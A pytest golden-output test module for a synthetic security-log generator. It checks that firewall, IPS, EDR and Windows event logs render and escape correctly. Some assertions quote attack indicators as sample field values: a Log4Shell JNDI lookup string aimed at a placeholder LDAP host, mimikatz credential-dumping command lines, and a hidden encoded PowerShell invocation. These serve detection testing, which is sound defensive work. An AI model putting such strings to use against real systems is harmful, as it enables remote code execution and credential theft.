"""Golden output of the fixture profiles.

Regenerate after an intended change to rendering or to a fixture profile:

    SYNTHLOG_UPDATE_GOLDEN=1 pytest tests/golden

then review the diff of the .log files before committing them.
"""

from __future__ import annotations

import json
import os
import shutil
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest
from typer.testing import CliRunner

from synthlog.cli.main import app
from synthlog.profiles.schema import CefBody, CsvBody, KvBody, LeefBody
from synthlog.validate.parsers import envelope
from synthlog.validate.parsers.cef import parse_cef
from synthlog.validate.parsers.csv import parse_csv
from synthlog.validate.parsers.kv import parse_kv
from synthlog.validate.parsers.leef import parse_leef

FIXTURES = Path(__file__).parents[1] / "fixtures" / "profiles"
HERE = Path(__file__).parent


def _fire(
    profile_id: str, fixture: Path, golden: Path, tmp_path, synthlog_home, *flags: str
) -> bytes:
    lib = tmp_path / "lib"
    vendor, product, log_type = profile_id.split(".")
    target = lib / vendor / product / f"{log_type}.yaml"
    target.parent.mkdir(parents=True)
    shutil.copy(fixture, target)
    synthlog_home.mkdir(parents=True, exist_ok=True)
    (synthlog_home / "config.yaml").write_text(f"library: {lib.as_posix()}\n", encoding="utf-8")

    result = CliRunner().invoke(
        app,
        ["fire", profile_id, "--count", "50", "--seed", "7", *flags]
        + ["--start", "2026-11-30T07:00:00Z"],
    )
    assert result.exit_code == 0, result.stderr
    if os.environ.get("SYNTHLOG_UPDATE_GOLDEN") == "1":
        golden.write_bytes(result.stdout_bytes)
    assert result.stdout_bytes == golden.read_bytes()
    return result.stdout_bytes


def test_fortigate_utm_ips_seed7(tmp_path, synthlog_home):
    _fire(
        "fortinet.fortigate.utm_ips",
        FIXTURES / "fortinet" / "fortigate" / "utm_ips.yaml",
        HERE / "fortinet.fortigate.utm_ips.seed7.log",
        tmp_path,
        synthlog_home,
    )


def test_panos_threat_seed7(tmp_path, synthlog_home):
    out = _fire(
        "panw.panos.threat",
        FIXTURES / "panw" / "panos" / "threat.yaml",
        HERE / "panw.panos.threat.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50
    assert lines[0].startswith("<14>Nov 30 07:00:0")  # RFC 3164 header, device zone is UTC
    body = CsvBody(type="csv")
    counts = set()
    for line in lines:
        split = envelope.split(line)
        assert split.type == "rfc3164"
        counts.add(len(parse_csv(split.body, body)))
    assert counts == {121}  # quoting never shifts a column
    # values that need CSV quoting: a comma, an embedded quote, surrounding spaces
    assert any(
        '"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like' in x
        for x in lines
    )
    assert any('"Scanner ""quoted"" agent, v1"' in x for x in lines)
    assert any('," padded agent ",' in x for x in lines)
    assert all(',"used-by-malware,able-to-transfer-file,' in x for x in lines)


def test_checkpoint_ips_seed7(tmp_path, synthlog_home):
    out = _fire(
        "checkpoint.firewall.ips",
        FIXTURES / "checkpoint" / "firewall" / "ips.yaml",
        HERE / "checkpoint.firewall.ips.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50
    assert lines[0].startswith("<134>1 2026-11-30T07:00:0")  # RFC 5424, UTC, `Z`
    assert " CP-GW-01 CheckPoint " in lines[0]
    body = KvBody(
        type="kv",
        quote_mode="always",
        pair_sep="; ",
        assign=":",
        prefix="[",
        suffix="]",
        escape={"\\": "\\\\", '"': '\\"', "]": "\\]"},
    )
    agents = set()
    for line in lines:
        split = envelope.split(line)
        assert split.type == "rfc5424"
        pairs = {p.key: p for p in parse_kv(split.body, body)}  # round trip: all values quoted
        assert all(p.quoted for p in pairs.values())
        agents.add(pairs["user_agent"].value)
    assert agents >= {"", "${jndi:ldap://203.0.113.77:1389/Exploit}", 'Scanner "quoted"; agent] v1'}
    assert any(r'user_agent:"Scanner \"quoted\"; agent\] v1"' in x for x in lines)  # " and ]
    assert all(r'policy_name=DC_Policy\]"; attack:' in x for x in lines)  # `]` escaped
    assert any(r'ends with backslash\\"' in x for x in lines)  # `\` escaped


@pytest.mark.parametrize("name", ["utm_ips"])
def test_fortigate_fixture_still_exists(name):
    assert (FIXTURES / "fortinet" / "fortigate" / f"{name}.yaml").is_file()


def test_vision_one_alert_seed7(tmp_path, synthlog_home):
    out = _fire(
        "trendmicro.vision_one.alert",
        FIXTURES / "trendmicro" / "vision_one" / "alert.yaml",
        HERE / "trendmicro.vision_one.alert.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50
    alerts = [json.loads(line) for line in lines]  # one compact JSON object per line
    assert all(line.startswith('{"schemaVersion":"1.11","id":"WB-') for line in lines)
    assert [a["id"].rsplit("-", 1)[1] for a in alerts] == [f"{i:05d}" for i in range(1, 51)]
    assert len({a["id"].split("-")[1] for a in alerts}) == 1  # one tenant
    for alert in alerts:
        assert alert["workbenchLink"].endswith("workbenchId=" + alert["id"])
        account, host = alert["impactScope"]["entities"]
        assert (account["entityType"], host["entityType"]) == ("account", "host")
        assert host["entityId"] == host["entityValue"]["guid"] == account["relatedEntities"][0]
        assert {i["relatedEntities"][0] for i in alert["indicators"]} == {host["entityId"]}
        assert alert["createdDateTime"].endswith("Z") and alert["updatedDateTime"].endswith("Z")
    # the made-up model carries characters that JSON must escape; non-ASCII stays as is
    nasty = [a for a in alerts if a["model"] == 'Fixture "Quoted" Model \\ Escapes']
    assert nasty and nasty[0]["description"] == (
        'Backslash C:\\Temp\\x, quote " and non-ASCII: café 日本語.'
    )
    assert any(r'"model":"Fixture \"Quoted\" Model \\ Escapes"' in x for x in lines)
    assert any("café 日本語" in x for x in lines)
    assert any(r'"value":"mimikatz.exe \"privilege::debug\"' in x for x in lines)
    assert any(r"C:\\Windows\\Temp\\mimikatz.exe" in x for x in lines)


def test_windows_security_seed7(tmp_path, synthlog_home):
    out = _fire(
        "microsoft.windows.security",
        FIXTURES / "microsoft" / "windows" / "security.yaml",
        HERE / "microsoft.windows.security.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50  # one event per line: the 4672 line breaks are character references
    ns = {"e": "http://schemas.microsoft.com/win/2004/08/events/event"}
    ids = set()
    names, paths = set(), set()
    for line in lines:
        assert line.startswith(
            "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        )
        root = ET.fromstring(line)  # well-formed, whatever the values hold
        ids.add(root.find("e:System/e:EventID", ns).text)
        data = {d.get("Name"): d.text for d in root.findall("e:EventData/e:Data", ns)}
        if "SamAccountName" in data:
            assert data["SamAccountName"] == data["TargetUserName"]
            names.add(data["TargetUserName"])
        if "ProcessName" in data and "TargetServerName" in data:
            paths.add(data["ProcessName"])
    assert ids == {"4624", "4625", "4648", "4672", "4720"}
    assert names >= {"R&D <svc> 'test'", 'ACME "quoted" & co'}
    assert paths >= {r"C:\Program Files\R&D <tools>\run's " + '"x".exe'}
    # escaped in the text, quotes left alone, and one event never spills into the next
    assert any("<Data Name='TargetUserName'>R&amp;D &lt;svc&gt; 'test'</Data>" in x for x in lines)
    assert any("<Data Name='TargetUserName'>ACME \"quoted\" &amp; co</Data>" in x for x in lines)
    assert any(r"R&amp;D &lt;tools&gt;\run's " + '"x".exe</Data>' in x for x in lines)
    assert any("&#xA;" in x and "SeDebugPrivilege" in x for x in lines)


def test_windows_sysmon_seed7(tmp_path, synthlog_home):
    out = _fire(
        "microsoft.windows.sysmon",
        FIXTURES / "microsoft" / "windows" / "sysmon.yaml",
        HERE / "microsoft.windows.sysmon.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50  # one event per line: the command lines have no line breaks
    ns = {"e": "http://schemas.microsoft.com/win/2004/08/events/event"}
    ids = set()
    for line in lines:
        assert line.startswith(
            "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        )
        root = ET.fromstring(line)  # well-formed, whatever the values hold
        ids.add(root.find("e:System/e:EventID", ns).text)
    assert ids == {"1", "3", "11"}
    # the encoded command line and the mimikatz one keep their quotes and backslashes
    assert any("<Data Name='CommandLine'>powershell.exe -NoP -W Hidden -Enc " in x for x in lines)
    assert any(r"<Data Name='Image'>C:\Windows\Temp\mimikatz.exe</Data>" in x for x in lines)
    assert any(r"<Data Name='ParentImage'>C:\Program Files\Microsoft Office" in x for x in lines)
    assert any("<Data Name='Description'>Windows PowerShell</Data>" in x for x in lines)


def test_gateway_cef_seed7(tmp_path, synthlog_home):
    out = _fire(
        "examplecorp.gateway.cef",
        FIXTURES / "examplecorp" / "gateway" / "cef.yaml",
        HERE / "examplecorp.gateway.cef.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50  # line breaks in values are written as \n and \r
    body = CefBody(type="cef")
    seen: dict[str, set[str]] = {}
    for line in lines:
        split = envelope.split(line)
        assert split.type == "rfc3164"
        assert split.body.startswith("CEF:0|ExampleCorp|Gateway|2.4|")
        pairs = parse_cef(split.body, body)  # round trip
        for pair in pairs:
            seen.setdefault(pair.key, set()).add(pair.value)
    assert seen["deviceEventClassId"] == {"100", "200", "300|alt"}
    assert seen["name"] >= {"Policy hit | inspected", r"Rule policy\default matched"}
    assert seen["request"] >= {"https://www.example.com/search?q=a=b&lang=en"}
    assert seen["filePath"] >= {"C:\\Temp\\report final.txt", "C:\\Temp\\ends with backslash\\"}
    assert seen["msg"] >= {
        "key=value inside, a | pipe and \\ backslash",
        "first line\nsecond line\r\nthird line",
    }
    # the escapes as written: header pipe and backslash, extension equals, backslash and breaks
    assert any("|300\\|alt|" in x for x in lines)
    assert any(r"|Rule policy\\default matched|" in x for x in lines)
    assert any(r"request=https://www.example.com/search?q\=a\=b&lang\=en" in x for x in lines)
    assert any(r"msg=first line\nsecond line\r\nthird line" in x for x in lines)
    assert any(r"msg=key\=value inside, a | pipe and \\ backslash" in x for x in lines)
    assert any(r"filePath=C:\\Temp\\ends with backslash\\ msg=" in x for x in lines)


def test_gateway_leef_seed7(tmp_path, synthlog_home):
    out = _fire(
        "examplecorp.gateway.leef",
        FIXTURES / "examplecorp" / "gateway" / "leef.yaml",
        HERE / "examplecorp.gateway.leef.seed7.log",
        tmp_path,
        synthlog_home,
        "--allow-draft",  # the fixture is validated, not approved
    )
    lines = out.decode("utf-8").splitlines()
    assert len(lines) == 50  # line breaks in values become a space
    body = LeefBody(type="leef", delimiter="^")
    seen: dict[str, set[str]] = {}
    for line in lines:
        split = envelope.split(line)
        assert split.body.startswith("LEEF:2.0|ExampleCorp|Gateway|2.4|")
        assert "|^|" in split.body
        for pair in parse_leef(split.body, body):  # round trip
            seen.setdefault(pair.key, set()).add(pair.value)
    assert seen["eventId"] == {"connection_allowed", "policy/hit"}  # `|` in a header field
    assert seen["msg"] == {
        "plain message",
        "caret   inside, a | pipe, key=value and \\ backslash",  # the caret became a space
        "first line second line",
    }
    assert seen["url"] >= {"https://www.example.com/search?q=a=b&lang=en"}
